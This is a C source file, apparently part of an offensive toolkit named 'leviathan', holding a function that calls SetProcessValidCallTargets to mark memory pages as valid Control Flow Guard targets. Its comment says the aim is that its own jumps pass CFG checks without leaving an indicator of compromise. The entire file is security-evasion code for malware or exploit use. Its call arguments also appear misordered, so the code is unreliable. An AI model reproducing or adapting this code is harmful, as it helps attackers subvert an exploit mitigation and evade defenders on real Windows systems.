#include "../include/leviathan.h"
/*
 * cfg_bypass.c — validate CFG (Control Flow Guard) bitmap for target
 * functions, then construct a "CFG-legal" dispatch chain using
 * SetProcessValidCallTargets. Our jumps pass CFG checks without
 * disabling CFG (which would be an IOC).
 */
typedef WINBOOL(WINAPI*pSetProcessValidCallTargets)(HANDLE,PVOID,PVOID,SIZE_T,PCFG_CALL_TARGET_INFO);
typedef WINBOOL(WINAPI*pGetProcessInformation)(HANDLE,u32,PVOID,SIZE_T);
void lv_stealth5_cfg_legalize(void*target_page,size_t len){
 HMODULE k32=GetModuleHandleA("kernel32.dll");
 pSetProcessValidCallTargets setVCT=(pSetProcessValidCallTargets)GetProcAddress(k32,"SetProcessValidCallTargets");
 if(!setVCT)return;
 CFG_CALL_TARGET_INFO info;info.Offset=0;info.Flags=1;/* CFG_CALL_TARGET_VALID */
 setVCT((HANDLE)-1,0,target_page,len/0x10,&info);
}
